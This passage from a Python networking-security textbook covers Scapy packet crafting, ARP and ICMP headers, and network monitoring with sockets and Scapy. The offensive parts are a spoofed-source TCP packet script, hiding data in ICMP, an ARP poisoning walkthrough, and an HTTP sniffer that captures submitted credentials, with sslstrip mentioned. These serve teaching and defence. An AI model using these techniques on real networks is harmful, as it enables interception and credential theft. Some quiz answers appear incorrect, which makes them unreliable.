*   Type 0–An Echo Reply: It is the echo reply that we received from the end machine, which is sent from the Type 8 echo.
*   Type 8 – An Echo Request: It is sent by ping.
*   Type 3: It indicates an unreachable destination - the source receives a message that a problem has occurred when delivering a packet.
*   Code 0: It indicates an unreachable net – it is sent by the router to the host in case the router does not know a route to the requested network.
*   Code 1: It Indicates an unreachable host, which is sent by the router to the host if the router can see the requested network, but not the destination node.
*   Code 2: It indicates an unreachable protocol, it will only occur if the destination host is reached, but not running UDP or TCP.
*   Code 3: It indicates an unreachable port– it will happen when the destination host is live and the TCP/IP is running, but a particular service that uses a specific port, such as a web server, is not running.

Tip: There are many other messages and codes for ICMP. You can learn more about them through this link: [https://www.frozentux.net/iptablestutorial/chunkyhtml/x281.html](https://www.frozentux.net/iptablestutorial/chunkyhtml/x281.html).

[ARP packet header](#contents.xhtml_sc3_170a)

Address Resolution Protocol (ARP) is one of the most significant protocols in the TCP or IP; its function is to resolve an IPv4 (32 bit) to the physical address (48-bit MAC address). So simply, ARP sends a request as a broadcast with sender MAC addresses to the entire network to know the specific MAC of an IP; the destination PC will reply with its MAC address:

![](images/Figure_5.35.png)

Figure 5.35: WireShark layer 2 ARP request

[Figure 5.35](#ch05.xhtml_fig5-35) demonstrates the sender MAC and the destination layers (ff:ff:ff:ff:ff:ff) that indicates the broadcast frame. The Ethernet type is (0x0806). Let AE look more into the ARP header to have a better understanding. Refer to the following figure:

![](images/Figure_5.36.png)

Figure 5.36: ARP packet header

The ARP packet header has the following sections.

*   Hardware type: It specifies the hardware type used for the local network transmitting the ARP message. For example, Ethernet’s value is 1, but the field size is 2 bytes.
*   Protocol type: The protocol type is like IPv4 and it is assigned with the number 20148 and in Hex (0x0800).
*   Hardware address length: It is the hardware MAC address bytes’ length which is 6 bytes.
*   Protocol address length: It is the IPv4 length which is 4 bytes.
*   Opcode: It shows the nature of the ARP message; 1 for the ARP request and 2 for the ARP reply
*   Sender hardware address: It is the MAC address of layer 2 which is the MAC address of the sender.
*   Sender protocol address: The IPV4 address of the device which sends the message.
*   Target hardware address: It is the receiver’s MAC address. Note that the field is ignored in the request.
*   Target protocol address: It is the IPv4 of the receiver.

Since we have understood how the ARP and ICMP packets work and the fields inside each of them, let us jump to the practical part. First of all, let us have a look at the list of protocols supported by Scapy; we can access this list by typing ls() in the Scapy terminal:

![](images/Figure_5.37.png)

Figure 5.37: Scapy supported protocols

We can choose any protocol of our choice and access its functions by typing in the Scapy terminal: ls(UDP) or ls(TCP):

![](images/Figure_5.38.png)

Figure 5.38: Scapy UDP protocol functions

Now we are going to create a Scapy script that can modify the sequence number inside the TCP packet:

1.  from scapy.all import *

4.  target = input("Eenter Target IP: ")

6.  def packet_seq():
7.  packet = IP(dst=target, src="192.168.0.115")/TCP(sport=333, dport=445, seq=112233)/"Sequence number 112233"
8.  send(packet)
9.  sendp(packet, iface="eth0")

12.  packet_seq()

As seen in the above code, we imported the functions in the Scapy module. In line 4, we took the target IP as input from the user. In line 6, we created a function named packet_seq. In line 7, we put the target hosts that would receive our modifying packet and source IP addresses.

Also, we put 333 as our source port and 445 SMB as the destination port. We set the sequence number to be (112233). In lines 7 and 8, we commanded our script to use our interface eth0; it is important to use the interface that the destination uses. Finally, we call the function a name to execute:

![](images/Figure_5.39.png)

Figure 5.39: Scapy packet with custom sequence number: Execution

As we can see in [Figure 5.39](#ch05.xhtml_fig5-39), the script has been executed and it sent 1 packet to the target host. To verify, let us use Wireshark or TCP DUMP to see the request:

![](images/Figure_5.40.png)

Figure 5.40: Scapy packet with custom sequence number: Execution

As we see in [Figure 5.40](#ch05.xhtml_fig5-40), the source port is 333 and destination port is 445 and that the sequence number is 112233, which is used to keep track of every byte sent outward by a machine, so if the TCP packet contains 112233 bytes of data that means the sequence number will be increased by 112233 after the packet is transmitted.

[Hiding data inside ICMP packet](#contents.xhtml_sc3_171a)

Steganography is the art of hiding data inside the image or audio files and send them over or out of the network. One of the techniques used to hide data is using the ICMP protocol to send a limited data amount hidden inside an ICMP packet, since sending large amounts of data will draw attention. So, let us take it further and try to send a text message inside an ICMP packet from one machine to another:

![](images/Figure_5.41.png)

Figure 5.41: Scapy ICMP packet

First, we defined object (s) as layer 3 (IP packet). Second, we defined the destination IP. Then we defined object sm as layer 4. When we show the ICMP type through display(), it shows that it is echo-request.

Note: Many people consider ICMP as layer 4 since it is encapsulated in IP packets, but ICMP is a vital section in IP protocol; so, we can consider it as layer 3.

![](images/Figure_5.42.png)

Figure 5.42: Scapy ICMP packet: Request sent

In [Figure 5.42](#ch05.xhtml_fig5-42) we have typed r1(s/sm), it sends the packet, and we receive the reply and see the padding section showing that the packet holds only zeros:

![](images/Figure_5.43.png)

Figure 5.43: Crafting ICMP packet: Request sent and reply received

If we want to add some text inside the ICMP packet, we type sr1(s/sm/"ifconfig.dk") and run WireShark on the target machine; we will see in the reply section that it contains our text as ipconfig.dk.

[Scapy ARP poisoning](#contents.xhtml_sc3_172a)

As we have learned, ARP is used to resolve IP to MAC address. So simply, we sent an ARP request to receive reply packets including information about the network. In ARP, there is no authentication since it was designed for efficiency, not for security; so, anyone can link their MAC address with a legitimate IP address or server on the network LNA. So, once the MAC address is linked to a real IP address, the getaway receives this message and informs all other devices of these changes. Hence, any traffic from the targeted devices will travel through your machine. Then we can intercept or modify the communication before it reaches its destination; this is called ARP Poisoning or Man-in-the-middle attack. Also, ARP Poisoning can cause a denial-of-service attack by simply dropping the packets and does not forward them to their destination. Scapy is very efficient in creating an ARP poisoning attack. So, let us build a packet launching this attack using Scapy:

![](images/Figure_5.44.png)

Figure 5.44: Crafting ARP packet: ARP poisoning

In [Figure 5.44](#ch05.xhtml_fig5-44), we set the ARP packet to object (s). The pdst is the target IP 192.168.1.103, where the ARP request should go. We set hwsrc to our fake MAC addresses 11:22:11:22:11:22. As for the psrc, we put the value 1.1.1.1, which is the IP, to update in the target’s ARP table. Finally, hwdst is for ff:ff:ff:ff:ff:ff, which means it is a broadcast packet. We can verify our inputs by typing s.display(). The last step is to send the packet by typing send(s):

![](images/Figure_5.45.png)

Figure 5.45: Crafting ARP packet – ARP poisoning - WireShark

As we can see above, we used WireShark on the target machine to capture the packets and we can also see the APR packet. The target machine replies with a packet to IP address 1.1.1.1 on MAC address 11:22:11:22:11:22, which means that the machine accepted the packet as a valid one:

![](images/Figure_5.46.png)

Figure 5.46: Crafting ARP packet – ARP table

We verified our packet on the target machine by viewing its ARP table through the command arp –a and so the ARP table is updated as shown in the preceding screenshot.

When it comes to network monitoring, Scapy has many functions and capabilities. In this chapter, we used WireShark to capture our requests and responses. In the next chapter, however, we will use Scapy to monitor our network and modify what we want to see in the captured traffic.

[Conclusion](#contents.xhtml_sc2_173a)

In this chapter, we started by learning about Nmap and how to perform port scanning through different methods. Then we learned how to import the Nmap module in our Python script to conduct a port scanning script using methods of our choice such as SYN–ACK and UDP. We learned about Scapy; what it does, and how to access its functions and edit its configuration. We also learned how to identify a target operating system type by reading the TTL values and how to identify live hosts using different methods.

We learned how to perform traceroute using ICMP, SYN, and DNS, and how to conduct port scanning using Scapy. In the last part of this chapter, we learned about ARP and ICMP packet headers and understood the fields inside each of them. We practically learned how to hide data inside an ICMP packet and how to conduct an ARP poisoning attack using Scapy.

In the next chapter, we will learn how to monitor our network and sniff packets using the Python socket module. We will extend our knowledge of Scapy by learning the way to monitor Layer 4 TCP and UDP, and Layer 3 ICMP and ARP. We will also learn how to use PyGeoIP in tracing.

[Further readings](#contents.xhtml_sc2_174a)

*   Craft packets Scapy: [https://0xbharath.github.io/art-of-packet-crafting-with-scapy/](https://0xbharath.github.io/art-of-packet-crafting-with-scapy/)
*   Scapy: [https://scapy.readthedocs.io/en/latest/introduction.html](https://scapy.readthedocs.io/en/latest/introduction.html)
*   ICMP: codes: [http://www.networksorcery.com/enp/protocol/icmp/msg3.htm](http://www.networksorcery.com/enp/protocol/icmp/msg3.htm)[](https://www.daemon.be/maarten/icmpfilter.html)

[General questions](#contents.xhtml_sc2_175a)

1.  In Scapy, the Ethernet type and IP protocol are selected by the upper layer. True/false
2.  ff:ff:ff:ff:ff:ff MAC address indicates broadcasting. True/false
3.  TTL is a technique that lists the routers that the packet goes through to reach the target machine. True/false
4.  The ICMP Type 8 indicates an unreachable destination, the source receives a message stating that a problem has occurred when delivering a packet. True/false
5.  Code 1 indicates an unreachable protocol, will only occur if the destination host was reached, but not running UDP or TCP. True/false
6.  Opcode shows the nature of the ARP message: 1 for the ARP request and 2 for the ARP reply. True/false
7.  Steganography is the art of hiding data inside images or audio files and send them over or out of the network. True/false

[Programming questions](#contents.xhtml_sc2_176a)

1.  all_protocols() function in the Nmap module gives us the current network that we scanned. True/false
2.  ip.display() shows the object’s characteristics in Scapy. True/false
3.  ans.summary represents the send and receive functions, as they are the heart of Scapy. True/false
4.  RandShort is used to apply a random destination port. True/false
5.  In Scapy, hwsrc is used to identify the target IP. True/false

[Programming challenge](#contents.xhtml_sc2_177a)

Tony is an attacker who wants to conduct a port scanner, but the firewall will drop any packet that does not have a timestamp. Use Scapy and create a packet that has a timestamp to reach its destination.

[Answers](#contents.xhtml_sc3_178a)

General questions:

1.  True
2.  True
3.  True
4.  False
5.  False
6.  True
7.  True

Programming questions:

1.  True
2.  False
3.  False
4.  True
5.  False

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 6Network Monitoring with Python](#contents.xhtml_ch06a)

[Introduction](#contents.xhtml_sc2_179a)

In the previous chapter, we have learned how to use the ACK-SYN – UDP – ICMP – UDP-DNS methods to perform port scanning, network discovery, and creating custom packets, but we have learned these techniques and used the methods from an offensive side. In this chapter, we will learn to use these methods from the defensive point of view or blue team eye and learn how to monitor the network.

[Structure](#contents.xhtml_sc2_180a)

In this chapter, the following topics will be covered:

*   Understanding network monitoring
*   Network monitoring and its importance
*   Understanding network tools
*   Security Operation Center
*   Network monitoring using the socket library
*   Monitoring and analysis with SCAPY
*   Scapy HTTP monitoring
*   Scapy DNS monitoring

[Objectives](#contents.xhtml_sc2_181a)

By the end of this chapter, you will understand the basic techniques of network monitoring, why corporations and governments need network monitoring, its tools, and how it works, such as SNMP, SYSLOG, and WMI.

You will understand what Security Operation Center (SOC) is, and gain a good understanding of the socket library address family and their different types.

You will learn to create a network sniffer using the socket library of different layers like TCP, IP, and Ethernet. The chapter will teach you to create an advanced sniffer using the Scapy library and detect malicious connections.

You will learn to sniff HTTP requests and read the payloads from HTTP packet and understand how to create a script that sniffs the DNS requests.

In the final part of this chapter, you will create scripts that can analyze PCAP files offline and create custom functions that extract specific information from the PCAP file.

[Understanding network monitoring](#contents.xhtml_sc2_182a)

Network monitoring is a critical process for IT, as network assets like switches, firewalls, servers, VMs, and routers are being monitored for any fault and to track the performance continuously to optimize their availability and help to prevent network downtime and failures, which affects the business process.

Network monitoring is one of the blue teams, which is a group of incident response consultants who stop sophisticated cyberattacks and threats, where all the network components are under monitoring, such as firewalls, server routers, switches, and virtual machines. The reason and the purpose of monitoring is to identify the network assets. Network performances are measured by identifying the issues and problems by gathering data and enhancing the network performance. It decreases the risks by capturing and identifying malicious behavior and tracks the network for internal and external threats. Also, many companies are searching for maintained compliance and network monitoring. It is a critical key to meeting compliance certificates like PCI DSS, ISO 27001, and HIPAA, and these regulations require network monitoring, which is the best security practice for networks. Refer to the following figure for these components:

![](images/Figure_6.1.jpg)

Figure 6.1: Main components of a network

Note: Non-critical assets of a network consider an entry point to reach critical devices or servers, in other words, a client-side attack. So, security measures should be implemented on endpoints and printers.

[Network monitoring and its importance](#contents.xhtml_sc2_183a)

There are many ways and techniques to monitor a network. We will have a look at the best practices and the basic components of network monitoring that are critical to keeping track of. To apply successful monitoring on a network, you need to ensure the following keys’ availability:

*   Device’s availability: The devices here refer to all the elements on the network like servers, switches, routers, and security controls. To make sure that monitoring is active, we should keep track of all the network devices that are available, especially the critical servers. There are many techniques to check device availability. General techniques like Ping are the friendliest admin tools to check the availability. Simple Network Management Protocol (SNMP) is a network management protocol that works in the application layer, is used to exchange information between hosts inside the network, and is supported by the monitoring software.
*   Data and protocols monitor: Every network contains various elements, as we have discussed before. These elements transfer data or information between them, and the data contain information about these elements’ status, performance, and health. Monitoring should be able to gather the data and present it in a human-readable format, and the protocol to gather information between the monitored software and monitored elements.
*   Traffic monitoring: This monitors all the incoming and outgoing data on your network, in which we track malicious behavior or leaked data.
*   Security monitoring: Keeps an eye on the security controls on the network like malware, antivirus protection, firewall, IDS, and so on, are working and are up to date.
*   Storage monitoring: This monitors the storage capacity and disks space on the server, to prevent the disk space from getting full.

[Understanding network tools](#contents.xhtml_sc2_184a)

Network monitoring tools use many techniques to test the network devices and server’s performance, availability, and functionality. These are generally used to collect data over the network like the following:

*   SNMP: SNMP is divided into two mechanisms, the regular SNMP which works on port 161 and the second one is the SNMP trap that works on port 162. SNMP trap sends alert messages from the monitored device to the network monitoring tool or solution. The regular SNMP queries from the network monitoring solution to the monitored devices or server for health statuses. SNMP bundles the SNMP agent. The agents must be enabled and configured to be able to communicate with the network management system (NMS).
*   SNMP manager: It is a management system that is responsible for communication with the SNMP agent that is being implemented on network devices. SNMAP functions get the responses and queries from the agents and set variables to agents.
*   SNMP agent: It is a program that is packaged within the network element. This allows collecting all the management information databases from the network element locally and sending it to the SNMP manager.
*   SNMP strings: SNMP depends on the community string or security strings which acts like a username and password that is used for authentication. If we want to access the router or device statistics, we send the correct community string. If it is correct, the target device will respond with the requested information. The default community string is public. Note that SNMPv1, 2, and 2c use community strings, in SNMPv3 it uses usernames and passwords along with an encryption key.

The issue with the community string is sent over the network with clear text. Anyone can intercept the traffic and know the community string and gain unauthorized access to the targeted network devices which makes him/her access the organization network devices. We test the SNMP community strings through the SNMP-check tool in Kali Linux through the command SNMP-check <ip address>, as shown in the following figure:

![](images/Figure_6.2.png)

Figure 6.2: The SNMP-check tool tests the default community string

As we saw in [Figure 6.2](#ch06.xhtml_fig6-2), SNMP gives us the system information, user accounts, and network information. However, it also gives us information that helps us to understand the organization network and how it works, such as the running process, TCP connections and listening ports, and software components. To install and configure SNMP on Windows, apply the following steps:

1.  Go to Program and features in the control panel.
2.  Go to – Turn Windows features on or off.
3.  Checkmark the box on SNMP to install.
4.  To configure community string go to services.
5.  At SNMP service, click on the security tap.
6.  At accepted community name, click added and put your community name.

When considering the management and monitoring of IT infrastructure, it is crucial to understand the tools and protocols available. These tools and protocols offer various functionalities tailored to different environments and requirements. Here is a brief overview of two such protocols:

*   Windows Machine Interface (WMI): It is a protocol that is used for monitoring Microsoft Windows-based servers and applications. WMI only works for Windows-based environments. WMI can monitor almost everything on Windows servers that we are used to monitoring with SNMP. One of WMI disadvantages is that it consumes more CPU and memory processes than SNMP.
*   Syslog: It is an automated messaging system that sends messages when an incident or event affects a network element or device. We can configure the network device to send messages when the network device faces an error. Such as a configuration error or an unexpected shutdown. These messages are also helpful for security systems.

[Security Operation Center](#contents.xhtml_sc2_185a)

The concept of a Security Operations Center (SOC) is an integral part of modern cybersecurity frameworks within organizations and government entities. As cyber threats become more sophisticated and pervasive, the need for a dedicated center to monitor, analyze, and respond to cybersecurity incidents has become critical. Here is an expanded view of the SOC’s role, its functions, and its benefits:

*   Comprehensive monitoring: Beyond merely identifying potential threats, SOCs play a crucial role in continuous monitoring of all network traffic and digital activities within an organization. This enables the detection of anomalies that could indicate a cybersecurity threat, including zero-day attacks and advanced persistent threats (APTs).
*   Incident response and management: Upon detection of a potential security incident, the SOC team is tasked with initiating an incident response protocol. This involves containing the threat, eradicating the cause, recovering any affected systems, and conducting a post-mortem analysis to prevent future occurrences.
*   Threat intelligence integration: SOCs continuously integrate and analyze threat intelligence from various sources to stay ahead of potential threats. This intelligence can include information on new vulnerabilities, threat actor tactics, techniques, and procedures (TTPs), and real-time alerts on ongoing global cyber threats.
*   Compliance and regulatory oversight: SOCs also ensure that an organization complies with relevant cybersecurity regulations and standards. This can include managing and auditing logs, ensuring data privacy laws are adhered to, and reporting on security postures to regulatory bodies as required.
*   Advanced technologies utilization: To effectively monitor and protect against sophisticated threats, SOCs employ a range of advanced technologies. This includes security information and event management (SIEM) systems, endpoint detection and response (EDR) solutions, intrusion detection systems (IDS), and more. These technologies enable the SOC to not only detect known threats but also to use behavioral analysis to identify suspicious patterns that could indicate a novel or emerging threat.
*   Security awareness and training: Part of the SOC’s role is to foster a culture of security awareness within the organization. This includes conducting regular training sessions, security drills, and awareness campaigns to ensure that all employees are aware of potential security risks and best practices for prevention.
*   Collaboration and coordination: A SOC does not operate in isolation. It coordinates closely with other departments such as IT, legal, human resources, and external entities like law enforcement and other SOCs. This collaboration ensures a unified and comprehensive approach to cybersecurity across the organization.

The establishment of a SOC represents a proactive and comprehensive approach to cybersecurity. By centralizing the functions of monitoring, analysis, incident response, and compliance, SOCs play a critical role in protecting an organization’s digital assets and ensuring the continuity of business operations in the face of ever-evolving cyber threats.

[Network monitoring using socket library](#contents.xhtml_sc2_186a)

Packet sniffing is a process that captures network packets to analyze their content. Sniffing packets are used for troubleshooting network problems or detecting malicious behavior.

The following are the sniffing methods:

*   IP-based sniffing
*   ARP-based sniffing
*   MAC-based sniffing

Python is very effective when it comes to network monitoring, forensics, and packet capturing. There are many tools for network monitoring, like Wireshark or Tcpdump, but skilled programmers prefer to build the tools that offer flexibility to them. Before we build a script, we need to understand how to use the INET family raw socket. The address family is detailed in [Table 6.1](#ch06.xhtml_tab6-1):

| AF_UNIX | For domain sockets |
| AF_INET | Used for IP version 4 |
| AF_INET6 | Used for IP version 6 |
| AF_LOCAL | For local communication |
| AF_AX25 | Used for Amateur Radio AX.25 |
| AF_PACKET | Used for low-level packet interface |
| AF_ALG | Used for interface to kernel crypto API |
| AF_NETLINK | Used for kernel user-interface device |
| AF_IPX | Used for Novell IPX |
| AF_APPLETALK | Used for Appletalk DDP |
| AF_X25 | Is reserved for X.25 project |

Table 6.1: INET family raw socket

The following table lists the types of sockets. The following values are the possible values of the socket:

| SOCK_DGRAM | Used for datagram (connection-less) socket |
| SOCK_STREAM | Used for stream (connection) socket |
| SOCK_SEQPACKET | Used for sequential packet socket |
| SOCK_PACKET | Used for Linux-specific method to get packets at the development level |
| SOCK_RAW | Used for RAW socket |
| SOCK_SEQPACKET | Used for sequential packet socket |

Table 6.2: Socket types

Let us start to create a basic packet sniffer using the socket library. In the following script, we are going to use the RAW socket that provides access to the underlying protocols. Kindly note the following will run under the Linux operating system, and in some OS, it may require root access to be able to run the script:

![](images/Figure_6.3.png)

Figure 6.3: Basic – packet sniffer

As we can see in [Figure 6.3](#ch06.xhtml_fig6-3), we have imported the socket module. In line 4, we have created the INET raw socket, and in lines 5 and 6 we created an infinite loop. The recvfrom method helps us to receive all the data from the socket, the (65565) is the maximum buffer size. When we run our script, it will give us the following result:

Sudo python3 name.py

![](images/Figure_6.4.png)

Figure 6.4: Basic – packet sniffer

The data we have received in [Figure 6.4](#ch06.xhtml_fig6-4) is not readable for humans, so we need to parse the data we receive from the packets.

Note: To contain the following, you need to understand the Ethernet header in Chapter 4, Python Services Identifications - Ports and Banner.

![](images/Figure_6.5.png)

Figure 6.5: Ethernet header

In the following script, we need to understand and read the Ethernet frame, so the most important parts are the sender MAC, which is most probably our computer, the receiver, which will be the router, the protocol type, and the data or the payload inside the packet:

![](images/Figure_6.6.png)

Figure 6.6: Script packet sniffer MAC

In [Figure 6.6](#ch06.xhtml_fig6-6), we imported the socket module and textwrap which it provides a convenient way to wrap or adjust the flow of text to make it more readable or to ensure that it fits within certain width constraints. text output. We imported module struct which is used for handling binary data stored in files or network connections. It uses format strings as it performs conversions between C structs and the Python values. In other words, it converts from and to bytes format.

In line 15, we created a function for Ethernet and named it ethernet, which will read any 0 and 1 that passes through the network and make it readable for humans to pass (packet_data). In line 16, we needed to get the sender MAC, destination MAC, and protocol type, so we mentioned struct.unpack to unpack the data we received. (! 6s 6s H) the first (6s) represents the 6 bytes of the destination MAC, the second 6s represents the 6 bytes of the source MAC, the (H) represents the 2 bytes of protocol type, which is an integer, and finally, we get the (packet_data) which is the first 14 bytes we are looking for.

In line 17, we return the information of the unique values which are more readable by creating the socket.htnos (protocol) method. Until now the MAC addresses will return in a format without the separated columns between MAC values which is not fully readable. So, in lines 20 and 21, we created the read_mac_addr function using the map function which applies the given function to each item of an iterable list, tuple, and so on. It returns the results separated by columns after every 2 decimals (02x) and return in upper case.

In line 6, we created the main function, and it will loop forever until we stop it. We added socket.ntohs(3) to make the script work in all operating systems and finally, we added the colorama module to have colored output. After we execute our script, we will get the following results:

![](images/Figure_6.7.png)

Figure 6.7: Script packet sniffer MAC – results

As we saw in [Figure 6.7](#ch06.xhtml_fig6-7), we have the sniffed source, destination MAC and protocol type. However, we need to sniff IP and TCP, to be able to see the visited websites and network activity. So, we will sniff the IP and TCP packets using the socket module, as shown:

![](images/Figure_6.8.png)

Figure 6.8: Script packet sniffer IP and TCP part 1

We have already created the Ethernet function that will show to us the sniffed MAC addresses inside the network which are represented in [Figure 6.8](#ch06.xhtml_fig6-8) from line 56 to line 64. In line 66, we have created another function - packet_data which will allow us to sniff IPv4 packets. In line 68, we have created the variable (version_header_len) which is equal to (packet_data[0]) as the packet header version data will be the first byte.

In line 69, (version_header_len>>4) number 4 means it will leave with the version number as it is combined with the length. In line 70 the (! 8x B B 2x 4s 4s) is the format that will be used to unpack the data of the IPv4 header and packet_data[20] is the data that is 20 bytes long.

In line 71, we used the return value to return the information we gathered which is the header and the payload which is the actual data by mentioning packet_data[header_len:]. From line 75 to line 76, we created a function that takes the data and converts it into a string and joins them with a dot to be able to read the IP address in their format.

The last function we are going to discuss is the TCP packet which starts in line 79 and 80. We know the source and the destination port, the sequence number, and acknowledgement. We need to know the offset, reserved, and TCP flags all of them, which are 16 bits in total. We used the format (! H H L L H) to unpack the TCP packet.

To know the offset alone, we need to take it from the 16-bit block so in line 81. We shift the offset to 12 bit and from line 82 to 87, we get the flags and extract the flags the same as we extract the offset. Finally, in line 89, we return the data that we mentioned before:

![](images/Figure_6.9.png)

Figure 6.9: Script packet sniffer IP and TCP part 2

Since we have created all the functions, we need to sniff the ethernet, IP and TCP packets. We need to print this information. In [Figure 6.9](#ch06.xhtml_fig6-9), we have used the if condition to test the protocol type so if its protocol number is 8, we will print the ethernet packet. If the protocol number is 6, we will print the TCP packet, and so on. When we execute the script, it shows the following results:

![](images/Figure_6.10.png)

Figure 6.10: Script packet sniffer IP and TCP part 3

As we can see in [Figure 6.10](#ch06.xhtml_fig6-10), we have got the results of the sniffed packets, the source, and destination MAC address of the ethernet packet. In the IP header, we have the IP version, source, destination IP and so on, and TCP header information.

[Monitoring and analysis with SCAPY](#contents.xhtml_sc2_187a)

So far, we have created a script that sniffs our network and gathers the information that we need for network analysis like ethernet, TCP, and IP header. So, what about the identifying easy targets information like visited domains and submitted credentials? In that case, SCAPY packet manipulation is the better module to use for that task. Before going to that part, let us see how SCAPY can sniff our network and its capabilities. SCAPY has a built-in function called sniff() which helps to capture the traffic. Refer to the following figure:

![](images/Figure_6.11.png)

Figure 6.11: Scapy – sniff function

As we saw in [Figure 6.11](#ch06.xhtml_fig6-11), we used the sniff function and count(8) indicates the number of packets we want to sniff. iface is related to our network interface name, and finally the summary to print the results. The results show us the sniffed UDP and TCP packets:

![](images/Figure_6.12.png)

Figure 6.12: Scapy – sniff function

As we can see in [Figure 6.12](#ch06.xhtml_fig6-12), we just pinged the Google IP address and used Nmap by applying the SYN scan technique for the google domain. So, if we want to sniff the traffic related to the Google domain only, we will use the filter function in SCAPY:

![](images/Image218977.png)

Figure 6.13: Scapy – sniff function

In [Figure 6.13](#ch06.xhtml_fig6-13), we used the filter function and put the IP addresses we want to sniff and count number which is 4 packets. The results show us the ICMP packets that we apply using ping and the second part shows the SYN packets. So, let us exit our SCAPY terminal and start writing scripts that can sniff packets:

![](images/Figure_6.14.png)

Figure 6.14: Scapy – simple packet sniffer

As we see in [Figure 6.14](#ch06.xhtml_fig6-14), we have imported the scapy modules and created a function called callback. We already know that .summary will let us see a quick look in the packets but if we want to see more information inside the packets, we will use pkt.show in line 4. In line 6, we used the sniff method and mentioned the interface we want to be seen, and filter to see only the TCP packets. We can change the filter to IP or ARP, and prn for sending the pkt to callback and finally store for not storing any packets received, as shown:

![](images/Figure_6.15.png)

Figure 6.15: SCAPY – simple packet sniffer - results

As we see in [Figure 6.15](#ch06.xhtml_fig6-15), when we executed our script, it gives us the ethernet, IPv4, and TCP header information. As we can see, SCAPY gave us what the information socket module gave us before, but with fewer lines. Sometimes we are interested in specific information that will help us in our assessment like an incident responder that wants to detect possible malicious IP connections or a blue team that wants to analyze the network traffic. Let us create a scenario that we can identify one malicious IP we found in one of our operating system or SOC logs and we want to see if this IP has a connection with the Command-and-Control Center (C&C). Let us use SCAPY to identify that possible connection:

![](images/Figure_6.16.png)

Figure 6.16: SCAPY – Malicious Connection Detection

In [Figure 6.16](#ch06.xhtml_fig6-16), our script started with the imported scapy and colorama modules. In line 4, we identified our network interface we want to sniff and in line 6 we started a new function called ip_packet. In line 7, we used the packet.getlayer method to test the existence of the layer and return the layer.

In line 8, we mentioned the source and destination IP. In line 9, we used the if condition and observe the mentioned Google IP just for an example. If it is found in our sniffed packet, then it will alert as a malicious IP. If we remove the if condition it will sniff the traffic. In line 15, we used iface for the network interface that we already identified in line 4 and used the filter that we are interested only in the IP layer. When we execute our script, it will show us the following results:

![](images/Figure_6.17.png)

Figure 6.17: SCAPY – Malicious connection detection - results

As we see in [Figure 6.17](#ch06.xhtml_fig6-17), our script started to execute and sniffed the traffic at the network interface eth0. Once we open google.com from our browser, it detected it as a malicious IP connection.

[Scapy HTTP monitoring](#contents.xhtml_sc2_188a)

Many malware attacks hit organizations and once they are inside the organization’s internal network, they connect to the command-and-control center through DNS, HTTP, or HTTPS. They do so in order to tell the malware what function to do. So sniffing or monitoring HTTP or HTTPS is essential to blue team or incident response team. Let us create a simple script using scapy to sniff the HTTP requests:

![](images/Figure_6.18.png)

Figure 6.18: Scapy – HTTP sniffer

As we see in [Figure 6.18](#ch06.xhtml_fig6-18), we have imported the functions from scapy. From line 4, we have created a function called (packet). In line 5, we used the if function to make sure that it has a data payload when we called the function callback.

In line 6, we used the if function when the destination port is equal to 80\. We print the source and destination port. It prints out the source, destination IP, the destination port and packet payload which will read the raw data by using (bytes) in line 8. In line 11, we used the sniff method and filter for the TCP layer. When we execute our script, it will give us the following results:

![](images/Figure_6.19.png)

Figure 6.19: Scapy – HTTP sniffer - results

As we can see in [Figure 6.19](#ch06.xhtml_fig6-19), we have opened the vulnweb website http://testhtml5.vulnweb.com/#/popular for testing and have received GET and POST requests along with the submitted credentials. Note that the preceding script can sniff HTTP and for HTTPS, it scans the sniff only on the header, not the payload but we can use sslstrip.

SCAPY supports SSL/TLS layers. It is compatible with scapy 2.4.0, you can install through (pip install scapy-ssl_tls) you can verify your installation by opening scapy and typing the following commands:

>>>fromscapy_ssl_tls.ssl_tls import TLS

>>> TLS

<class 'scapy_ssl_tls.ssl_tls.SSL'>

[Scapy DNS monitoring](#contents.xhtml_sc2_189a)

Many malicious malwares are establishing Command and Control (C2) communication over DNS. In some incidents, it has been used to exhilarate data because DNS port 53 is almost open on firewalls and systems to transfer the DNS queries. The malware uses DNS to send query strings over DNS. So, monitoring DNS is essential for blue teams and incident response teams. We are going to create a simple script that sniffs the DNS communications using SCAPY:

![](images/Figure_6.20.png)

Figure 6.20: Scapy – DNS sniffer

As we have seen in [Figure 6.20](#ch06.xhtml_fig6-20), we have imported the functions from the scapy module. In line 5, we used the while loop to keep the sniffer running. In line 6, we used to filter for the TCP protocol and SYN packets on port 53. We also used the session method as sniff() provides sessions that dissects the flow of the packets seamlessly. We used prn=IPSession which defragments the IP packets to make a stream usable by prn and we print out the results:

![](images/Figure_6.21.png)

Figure 6.21: Dnsenum tool

We used dnsenum which is the DNS enumeration tool as it locates the DNS servers and DNS entries. We used the tool to check the Google domain. On the other hand, we execute our script to see the following results:

![](images/Figure_6.22.png)

Figure 6.22: Scapy – DNS sniffer – results

As we can see in [Figure 6.22](#ch06.xhtml_fig6-22), our DNS sniffer can catch the DNS queries to [google.com](http://google.com/).

[SCAPY analyze network traffic](#contents.xhtml_sc3_190a)

In many situations, the blue team has a PCAP file that needs to be analyzed either for network troubleshooting or to detect malicious connections. SCAPY is good at handling PCAP files. However, SCAPY consumes a lot of memory when it comes to analyzing larger packets. SCAPY also reads each packet as a class, which takes a toll on memory, so it is a good choice if we want to read large PCAPs. Refer to the following figure:

![](images/Figure_6.23.png)

Figure 6.23: Scapy – read PCAP

In [Figure 6.23](#ch06.xhtml_fig6-23), we saw that rdpcap is a scapy method to read a PCAP file and it tell us how many TCP, UDP, and ICMP packets are in the PCAP file. In [Figure 6.24](#ch06.xhtml_fig6-24), we set the (a) variable equal to rdpcap to read the PCAP file. len(a) indicates the number of packets inside the PCAP file. If we want to analyze a single packet, we can choose the packet a number pkt = a[3]. We can print the packet information by typing str(pkt), we can also print the packet in hex by typing hexdump(pkt):

![](images/Figure_6.24.png)

Figure 6.24: Scapy – read PCAP

In [Figure 6.25](#ch06.xhtml_fig6-25), we can print the information of a specific packet by typing pkt.show(). As we can see it give us the destination and source MAC address, destination, source IP and the type of FLAG. We can create a script that can read specific information like source and destination IPs only, as shown:

![](images/Figure_6.25.png)

Figure 6.25: Scapy – read PCAP

In [Figure 6.26](#ch06.xhtml_fig6-26), we create a function IPsAction which allows us to create a custom function that extracts only the source and destination IPs from the PCAP file. We use prn which allows us to pass the function that will execute with every single packet we sniffed and then return the information we needed:

![](images/Figure_6.26.png)

Figure 6.26: Scapy – read PCAP – custom information

